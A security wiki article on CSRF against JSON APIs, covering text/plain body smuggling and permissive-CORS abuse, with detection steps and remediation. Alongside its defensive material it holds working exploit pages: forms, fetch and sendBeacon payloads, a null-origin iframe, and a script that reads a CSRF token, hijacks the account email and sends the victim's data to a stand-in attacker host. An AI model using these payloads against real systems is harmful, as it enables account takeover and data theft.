# CSRF in JSON and CORS Contexts

A JSON API is not automatically CSRF-safe — it is protected only by the CORS preflight, and both a lax server-side content-type check and a permissive CORS policy hand that protection straight back to the attacker.

> [!WARNING]
> Authorised testing only. Forging authenticated API calls in a victim's browser against a system you do not own or are not contracted to test is unauthorised access. Use your own accounts against in-scope hosts.

Classic form-based CSRF, covered in [[Cross-site-Request-Forgery-(CSRF-XSRF)]], works because an HTML `<form>` can be submitted cross-origin without JavaScript's permission. Modern APIs take `Content-Type: application/json`, which a form cannot produce — and that accident of the HTML spec, not any deliberate defence, is what protects most of them. This note is about the two ways that accident stops holding.

---

## Overview — why a JSON endpoint is usually (but not always) safe

The browser divides cross-origin requests into two classes. Requests that could have been made by a plain HTML form or an `<img>` tag are sent immediately; anything more expressive is **preflighted** with an `OPTIONS` request that the server must approve before the real request is issued.

A cross-origin request avoids the preflight only if it uses `GET`, `HEAD` or `POST` and sets no headers outside the **CORS-safelist**. Per MDN, the safelisted request headers are `Accept`, `Accept-Language`, `Content-Language`, `Content-Type` and `Range`, and `Content-Type` is safelisted only when its media type — ignoring parameters — is one of:

```text
application/x-www-form-urlencoded
multipart/form-data
text/plain
```

`application/json` is **not** on that list. So this exploit page fails:

```javascript
// Attacker page. This does NOT reach the endpoint unless CORS allows it:
// the browser first sends OPTIONS, and only issues the POST if the
// preflight response approves the method AND the content-type header.
fetch('https://api.victim.example/v1/email', {
  method: 'POST',
  credentials: 'include',
  headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify({ email: 'attacker@evil.example' })
});
```

The preflight the browser sends first:

```http
OPTIONS /v1/email HTTP/1.1
Host: api.victim.example
Origin: https://attacker.example
Access-Control-Request-Method: POST
Access-Control-Request-Headers: content-type
```

If the response does not approve both the method and the `content-type` header for that origin, the `POST` is **never sent**. No cookie leaves the browser, no state changes. That is the whole of the default protection — and note what it is not: it is not the server checking anything, and it is not authentication. Remove the preflight and the endpoint is bare.

There are exactly two ways to remove it: build a body the server accepts using a *safelisted* content type, or get the server to approve the preflight.

---

## Path 1 — `text/plain` content-type smuggling

Many JSON handlers read the raw request body and parse it, never inspecting `Content-Type`. If the server will parse a body labelled `text/plain` as JSON, a plain HTML form is enough.

Here is the vulnerable endpoint. Every bug in it is common in real code:

```php
<?php
// vulnerable: /api/v1/email.php
session_start();
header('Content-Type: application/json');

if (empty($_SESSION['user_id'])) {
    http_response_code(401);
    exit('{"error":"unauthenticated"}');
}

// BUG 1: the request's Content-Type is never checked — any body is parsed as JSON.
// BUG 2: no CSRF token; the session cookie alone authorises the state change.
// BUG 3: no Origin / Sec-Fetch-Site check.
$body = json_decode(file_get_contents('php://input'), true);

if (!is_array($body) || empty($body['email'])) {
    http_response_code(400);
    exit('{"error":"bad request"}');
}

$stmt = $pdo->prepare('UPDATE users SET email = ? WHERE id = ?');
$stmt->execute([$body['email'], $_SESSION['user_id']]);

echo json_encode(['ok' => true, 'email' => $body['email']]);
```

### The encoding trick

A form with `enctype="text/plain"` uses the WHATWG HTML **text/plain encoding algorithm**, which is brutally simple. For each name/value pair it appends the name, a single `=`, the value, and a CRLF — with **no escaping of any kind**:

```text
name=value␍␊
```

That means the attacker controls the whole body verbatim, apart from one mandatory `=` between name and value and a trailing CRLF. Split a JSON document across the `=` so that the `=` lands inside a string value, and the CRLF becomes trailing whitespace:

```html
<!doctype html>
<html>
  <head>
    <title>Redeeming your voucher…</title>
    <meta name="referrer" content="no-referrer">
  </head>
  <body>
    <p>Please wait…</p>

    <!-- enctype="text/plain" is what makes this work: the Content-Type is
         CORS-safelisted, so NO preflight is sent, and the body is emitted
         verbatim as  name  +  "="  +  value  +  CRLF. -->
    <form id="x"
          action="https://api.victim.example/api/v1/email.php"
          method="POST"
          enctype="text/plain">
      <input type="hidden"
             name='{"email":"attacker@evil.example","padding":"'
             value='"}'>
    </form>

    <script>document.getElementById('x').submit();</script>
  </body>
</html>
```

The wire request the browser produces:

```http
POST /api/v1/email.php HTTP/1.1
Host: api.victim.example
Origin: https://attacker.example
Content-Type: text/plain
Content-Length: 51
Cookie: PHPSESSID=8f3c1a...

{"email":"attacker@evil.example","padding":"="}
```

That body is valid JSON. The `=` sits harmlessly inside the `padding` string, and the trailing CRLF is JSON whitespace — RFC 8259 counts space, tab, CR and LF as insignificant whitespace, so parsers ignore it:

```bash
# Deterministic check across three parsers, run locally:
python3 -c 'import json; print(json.loads("{\"a\":\"=\"}\r\n"))'
node    -e 'console.log(JSON.parse("{\"a\":\"=\"}\r\n"))'
php     -r 'var_dump(json_decode("{\"a\":\"=\"}\r\n", true));'
```

All three accept it.

### Rules of thumb for building the payload

- The `=` must land inside a **string value**, where JSON tolerates an arbitrary character. A throwaway `"padding"` key is the standard device — do not hide it in a value you actually need, or `{"email":"attacker@evil.example` + `=` + `"}` sets the email to `attacker@evil.example=`.
- The other two safelisted types do not work: `application/x-www-form-urlencoded` percent-encodes `{`, `"` and `:` in field names, and `multipart/form-data` wraps the body in boundary markers. `text/plain` is the only one that emits the bytes untouched.
- Nested structures work the same way — the split point just has to fall inside a string.

### The scripted equivalent

The same body can be sent with `fetch()` in `no-cors` mode, which is useful when the payload needs to be computed at runtime. MDN specifies that under `no-cors` "the method may only be one of `HEAD`, `GET` or `POST`", "the headers may only be CORS-safelisted request headers", and "the response is *opaque*, meaning that its headers and body are not available to JavaScript, and its status code is always `0`":

```javascript
// Attacker page. No preflight, because text/plain is safelisted.
// The response is opaque — this is a blind, fire-and-forget CSRF.
fetch('https://api.victim.example/api/v1/email.php', {
  method: 'POST',
  mode: 'no-cors',
  credentials: 'include',                       // attach the victim's cookie
  headers: { 'Content-Type': 'text/plain' },
  body: '{"email":"attacker@evil.example"}'     // no padding key needed here
});
```

Note the advantage over the form: `fetch()` controls the body byte-for-byte, so the `=`/CRLF gymnastics disappear entirely. The trade-off is that `credentials: 'include'` on a cross-site request is still subject to the cookie's `SameSite` attribute — see [[SameSite-Cookie-Bypass]] — and this is a subresource request, so it is blocked by `Lax` where the form-navigation route might not be.

`navigator.sendBeacon()` is a third variant worth testing. The Beacon specification sets the request's credentials mode to `include`, and sets the CORS mode to `no-cors` when the supplied `Content-Type` is a CORS-safelisted request-header value, "otherwise, a CORS preflight is made":

```javascript
// Beacon: POST, credentials included, no preflight for a safelisted type.
navigator.sendBeacon(
  'https://api.victim.example/api/v1/email.php',
  new Blob(['{"email":"attacker@evil.example"}'], { type: 'text/plain' })
);
```

### Server behaviours that enable Path 1

The bug is always "the server parses the body without checking what it claims to be". Concretely, look for:

- A handler that reads the raw stream — `php://input`, a raw `request.body`, `request.getInputStream()` — and calls a JSON parser on it unconditionally.
- A body-parsing middleware configured to accept everything, such as an Express `json()` parser mounted with a `type` matcher of `*/*` or `text/*` instead of the default `application/json`.
- A framework that content-negotiates on the *`Accept`* header or a `?format=json` parameter rather than on `Content-Type`.
- An endpoint accepting *both* a form-encoded and a JSON body, with the CSRF check on only one of those code paths — the same class of gap as the method-dependent validation in [[CSRF-Token-Flaws]].
- A parameter carve-out: the safelist ignores parameters, so `Content-Type: text/plain; charset=utf-8` is still safelisted, and a server matching on an `application/json` *substring* may accept a crafted value. Test exact strings rather than assuming.

---

## Path 2 — a permissive CORS policy hands back the preflight

If the server *does* enforce `Content-Type: application/json`, the attack turns entirely on CORS. The mechanics and misconfiguration catalogue live in [[Cross-Origin-Resource-Sharing-(CORS)]]; what follows is specifically what each configuration means for **CSRF** — that is, for *writing*, not just reading.

The decision table. `Origin` here is the attacker's:

| Server response to the preflight | Real request sent? | Cookies attached? | Response readable? | CSRF? |
| --- | --- | --- | --- | --- |
| No `Access-Control-Allow-*` headers | No | — | — | **No** |
| `ACAO: *`, no `ACAC` | Yes, but only with `credentials: omit` | **No** | Yes (uncredentialed) | **No** (nothing is authenticated) |
| `ACAO: <reflected origin>`, `ACAC: true`, `ACAM: POST`, `ACAH: content-type` | Yes | **Yes** | **Yes** | **Yes — full read+write** |
| `ACAO: null` accepted, `ACAC: true` | Yes, from a sandboxed iframe | **Yes** | **Yes** | **Yes** |
| `ACAO` matched by a weak regex the attacker satisfies | Yes | Yes | Yes | **Yes** |
| `ACAO: <any subdomain>`, `ACAC: true`, attacker has XSS on one | Yes | Yes | Yes | **Yes** |

Two precision points that testers get wrong in both directions:

1. **`Access-Control-Allow-Origin: *` is not a CSRF finding on a cookie-authenticated endpoint.** MDN is explicit that for credentialed requests "the server must explicitly specify the client's origin in the `Access-Control-Allow-Origin` response header (that is, `*` is not allowed)". With `*`, the browser refuses to attach the cookie, so there is nothing to forge. It is still a data-exposure finding for anything that needs no authentication.
2. **`Access-Control-Allow-Headers: *` does not work for credentialed requests either.** MDN: "The value `*` only counts as a special wildcard value for requests without credentials … In requests with credentials, it is treated as the literal header name `*` without special semantics." A server that wildcards its allowed headers but reflects the origin with `ACAC: true` will therefore *fail* the preflight for `content-type` — a genuine misconfiguration that accidentally prevents this specific attack. Confirm rather than assume.

### The full-CORS exploit

When the server reflects the origin and allows credentials, the attacker gets more than CSRF — they get an authenticated API client running in the victim's browser. That means an anti-CSRF token is no longer a defence, because it can simply be **read**:

```html
<!doctype html>
<html>
  <head><title>Loading</title></head>
  <body>
    <script>
      const API = 'https://api.victim.example';

      (async () => {
        // Step 1 — READ. Permissive CORS lets the attacker's origin read the
        // authenticated response, including any anti-CSRF token in it.
        const me = await fetch(API + '/v1/me', {
          credentials: 'include',
          mode: 'cors'
        }).then(r => r.json());

        // Step 2 — WRITE. The preflight for this POST is approved by the same
        // policy, so the state-changing request is issued with the victim's
        // cookie AND a legitimately-obtained token.
        await fetch(API + '/v1/email', {
          method: 'POST',
          credentials: 'include',
          mode: 'cors',
          headers: {
            'Content-Type': 'application/json',
            'X-CSRF-Token': me.csrfToken
          },
          body: JSON.stringify({ email: 'attacker@evil.example' })
        });

        // Step 3 — exfiltrate proof.
        navigator.sendBeacon('https://attacker.example/collect',
                             JSON.stringify(me));
      })();
    </script>
  </body>
</html>
```

This is the interaction that matters: **a permissive CORS policy defeats the synchroniser token pattern.** A reviewer who has signed off on "we use CSRF tokens" and separately signed off on "we reflect the Origin so our SPA works" has, between the two decisions, shipped an unauthenticated write primitive.

### The `null` origin variant

If the allowlist accepts the literal string `null`, a sandboxed iframe supplies it — `sandbox` without `allow-same-origin` gives the document an opaque origin, which serialises to `null`:

```html
<!doctype html>
<html>
  <body>
    <iframe sandbox="allow-scripts" srcdoc="
      &lt;script&gt;
        fetch('https://api.victim.example/v1/email', {
          method: 'POST',
          credentials: 'include',
          mode: 'cors',
          headers: {'Content-Type':'application/json'},
          body: '{&quot;email&quot;:&quot;attacker@evil.example&quot;}'
        });
      &lt;/script&gt;">
    </iframe>
  </body>
</html>
```

### Preflight caching

`Access-Control-Max-Age` caches the preflight result. It does not create a vulnerability by itself, but it does change testing: after one approved `OPTIONS`, subsequent identical requests skip the preflight for the cached duration, so a "fixed" server may appear still-vulnerable in a browser that cached the old approval. Clear the browser's preflight cache (or use a fresh profile) before re-testing a remediation.

---

## Impact

| Condition | Impact |
| --- | --- |
| Server parses any content type as JSON | Blind CSRF on every state-changing API route; no CORS involvement, works from any site |
| Same, plus the endpoint is administrative | Privileged state change — role grant, user creation, config change — as the victim admin |
| Origin reflected + `ACAC: true` | Read **and** write as the victim; anti-CSRF tokens are read out of responses and replayed |
| `null` origin allowed + `ACAC: true` | Same, reachable from a sandboxed iframe, `data:` URL or some sandboxed embed contexts |
| Weak origin regex / trusted subdomain with XSS | Same, chained from an otherwise low-severity subdomain issue |
| `ACAO: *` only | Data exposure on unauthenticated routes; **not** CSRF on cookie-authenticated ones |

The usual escalation is identical to form CSRF: change the account email, trigger a password reset, take over the account. On an API the blast radius is often wider, because a single JSON route may accept a role, a permission set or a webhook URL that a rendered form never exposed.

---

## Detection

**Step 1 — does the server care about `Content-Type`?** This is one request, and it is the highest-value test on any JSON API.

```bash
command -v curl && curl --version | head -1
```

```bash
# Baseline: the legitimate call.
curl -s -i -X POST 'https://api.victim.example/v1/email' \
  -b 'PHPSESSID=<your-test-session>' \
  -H 'Content-Type: application/json' \
  --data '{"email":"canary+1@example.com"}'

# The test: identical body, safelisted content type.
# If this also succeeds, the endpoint is form-reachable and CSRFable.
curl -s -i -X POST 'https://api.victim.example/v1/email' \
  -b 'PHPSESSID=<your-test-session>' \
  -H 'Content-Type: text/plain' \
  --data '{"email":"canary+2@example.com"}'

# And the exact bytes a text/plain form would emit, CRLF included.
printf '{"email":"canary+3@example.com","padding":"="}\r\n' \
  | curl -s -i -X POST 'https://api.victim.example/v1/email' \
      -b 'PHPSESSID=<your-test-session>' \
      -H 'Content-Type: text/plain' --data-binary @-
```

Also try `application/x-www-form-urlencoded` and `multipart/form-data` with the same JSON body, and try sending **no** `Content-Type` at all. Confirm the *state change*, not the status code.

**Step 2 — probe the preflight.** A hand-rolled `OPTIONS` tells you exactly what the browser would be told:

```bash
curl -s -i -X OPTIONS 'https://api.victim.example/v1/email' \
  -H 'Origin: https://attacker.example' \
  -H 'Access-Control-Request-Method: POST' \
  -H 'Access-Control-Request-Headers: content-type, x-csrf-token' \
  | grep -i '^access-control\|^HTTP/'
```

Read the response against the decision table above. The four headers that decide it are `Access-Control-Allow-Origin`, `Access-Control-Allow-Credentials`, `Access-Control-Allow-Methods` and `Access-Control-Allow-Headers`. Repeat with `Origin: null`, with `https://victim.example.attacker.example`, and with a legitimate subdomain, exactly as in [[Cross-Origin-Resource-Sharing-(CORS)]].

**Step 3 — confirm in a browser.** `curl` proves what the server says; only a browser proves what the browser does. Host the exploit page on a genuinely different site (a throwaway domain, or a local server on a different registrable domain — not a different port, which is same-site), log in as the test user in the same profile, and load it. Watch the DevTools **Network** tab for the `OPTIONS`, the `POST`, and the request's **Cookies** tab to confirm the session cookie was actually attached and not excluded for SameSite reasons.

**Step 4 — code review.** The signal is a JSON parse on a body whose declared type was never validated, or a CORS policy built from the request's own `Origin`:

```bash
# Raw body read then JSON-decoded — check each hit for a nearby CONTENT_TYPE guard.
grep -rn "php://input" --include='*.php' .

# Express body parsers mounted with a permissive `type` matcher (the default is safe).
grep -rnE "express\.json\(|bodyParser\.json\(" --include='*.js' --include='*.ts' . | grep -E "type\s*:"

# CORS middleware that reflects the request origin.
grep -rniE "origin\s*:\s*(true|req\.headers\.origin|function|\(origin)" --include='*.js' --include='*.ts' .
grep -rn "Access-Control-Allow-Origin" --include='*.php' --include='*.py' . | grep -i "HTTP_ORIGIN\|headers\['origin'\]"
```

**Step 5 — sweep.** In [[Burp-Suite]], resend every JSON `POST`/`PUT`/`PATCH` in the proxy history with `Content-Type: text/plain` and diff the responses. Confirm each hit by hand — an API returning `200` with `{"error":...}` is not a finding.

---

## Remediation

**1. Reject the body if the content type is wrong.** This is the fix that closes Path 1 outright, and it costs three lines:

```php
<?php
// secure: fail closed on content type before touching the body.
$ct = $_SERVER['CONTENT_TYPE'] ?? '';
$mime = strtolower(trim(explode(';', $ct)[0]));   // strip charset and other params

if ($mime !== 'application/json') {
    http_response_code(415);                       // Unsupported Media Type
    header('Content-Type: application/json');
    exit('{"error":"content-type must be application/json"}');
}

$body = json_decode(file_get_contents('php://input'), true, 512, JSON_THROW_ON_ERROR);
```

```javascript
// Express — the default type matcher is already correct; do not widen it.
app.use(express.json());                  // matches application/json only
// app.use(express.json({ type: '*/*' })); // <- this line is the vulnerability
```

Apply it in one place — a middleware or a base controller — so no route can be added later without it.

**2. Require a header the browser cannot set cross-origin without a preflight.** A custom header such as `X-Requested-With: XMLHttpRequest` or `X-CSRF-Token` is outside the CORS safelist, so any cross-origin caller must pass a preflight to send it. OWASP's cheat sheet describes exactly this: "All modern browsers designate requests with custom headers as 'to be preflighted'." This only holds if the CORS policy does not itself approve that header for arbitrary origins, which is why (3) is not optional.

**3. Keep the CORS policy tight, and treat it as part of the CSRF design.**

```php
<?php
// secure: strict allowlist. Never reflect $_SERVER['HTTP_ORIGIN'] unvalidated.
$allowed = [
    'https://app.victim.example',
    'https://admin.victim.example',
];

$origin = $_SERVER['HTTP_ORIGIN'] ?? '';

if (in_array($origin, $allowed, true)) {          // exact string match, no regex
    header('Access-Control-Allow-Origin: ' . $origin);
    header('Access-Control-Allow-Credentials: true');
    header('Access-Control-Allow-Methods: GET, POST, PUT, DELETE');
    header('Access-Control-Allow-Headers: Content-Type, X-CSRF-Token');
    header('Vary: Origin');                        // required for correct caching
}
// No else branch: unknown origins get no CORS headers at all.
```

Rules: exact-match an allowlist, never a regex and never a substring; never emit `Access-Control-Allow-Credentials: true` alongside a reflected wildcard-equivalent; never allow the literal origin `null`; always send `Vary: Origin` so a shared cache cannot serve one origin's approval to another.

**4. Still ship a CSRF token.** Content-type enforcement and CORS are both *browser-mediated*; a bug in either removes them entirely, and neither survives an XSS on the origin. Use the synchroniser token or signed double-submit pattern from [[CSRF-Token-Flaws]], and validate it on every unsafe method with no content-type-dependent code path.

**5. Add Fetch Metadata as an origin-accurate check.** Reject unsafe requests carrying `Sec-Fetch-Site: cross-site`. MDN's compatibility data records support in Chrome 76+, Firefox 90+ and Safari 16.4+; treat the header's absence as "legacy client" and fall through to the token check rather than allowing the request outright.

```php
<?php
// defence in depth: reject obvious cross-site writes early.
$site = $_SERVER['HTTP_SEC_FETCH_SITE'] ?? null;

if ($site === 'cross-site' && !in_array($_SERVER['REQUEST_METHOD'], ['GET','HEAD'], true)) {
    http_response_code(403);
    exit('{"error":"cross-site request rejected"}');
}
// $site === null  -> older browser or non-browser client: fall through to the token check.
```

**6. Mark the session cookie.** `SameSite=Strict` (or `Lax` with the split read/write cookie pattern), `Secure`, `HttpOnly`, and the `__Host-` prefix — with the caveats in [[SameSite-Cookie-Bypass]] and [[Cookie-Attributes]].

---

## References

- MDN — *CORS-safelisted request header* (the safelist and the `Content-Type` media types): <https://developer.mozilla.org/en-US/docs/Glossary/CORS-safelisted_request_header>
- MDN — *RequestInit* (`no-cors` method/header restrictions, `credentials: include` and the `*`-not-allowed rule): <https://developer.mozilla.org/en-US/docs/Web/API/RequestInit>
- MDN — *Access-Control-Allow-Headers* (wildcard has no special meaning for credentialed requests): <https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Access-Control-Allow-Headers>
- WHATWG HTML Standard — *Plain text form data* (the `text/plain` encoding algorithm): <https://html.spec.whatwg.org/multipage/form-control-infrastructure.html#plain-text-form-data>
- W3C — *Beacon* specification, §3 Processing Model (credentials mode `include`; `no-cors` for safelisted `Content-Type`, otherwise a preflight): <https://w3c.github.io/beacon/>
- IETF RFC 8259 — *The JavaScript Object Notation (JSON) Data Interchange Format*, §2 (insignificant whitespace includes CR and LF): <https://www.rfc-editor.org/rfc/rfc8259>
- OWASP — *Cross-Site Request Forgery Prevention Cheat Sheet* (custom headers and preflight, defence ordering): <https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html>
- MDN — *Sec-Fetch-Site* browser compatibility: <https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Sec-Fetch-Site>

---

## Related

- [[Cross-site-Request-Forgery-(CSRF-XSRF)]] — the base attack whose form-submission model this note extends to JSON APIs.
- [[Cross-Origin-Resource-Sharing-(CORS)]] — the misconfiguration catalogue and read-side exploitation this note builds the write-side onto.
- [[CSRF-Token-Flaws]] — the token defence that a permissive CORS policy renders readable and therefore useless.
- [[SameSite-Cookie-Bypass]] — whether the victim's cookie is attached at all to the subresource requests used here.
- [[Same-Origin-Policy]] — the boundary CORS relaxes, and the reason an opaque `null` origin exists.
- [[Cookie-Attributes]] — `Secure`, `HttpOnly` and the `__Host-` prefix on the cookie these requests ride on.
- [[JSON-Web-Tokens(JWT)]] — a token in an `Authorization` header is not auto-attached by the browser, which changes the CSRF calculus entirely.
- [[Burp-Suite]] — Repeater and site-map replay for the content-type and preflight matrices.
- [[Crypto-and-Configuration/HTTP-Security-Response-Headers/HTTP-Security-Response-Headers|HTTP Security Response Headers]] — where `Access-Control-*` and `Vary` sit among the response headers reviewed on an engagement.
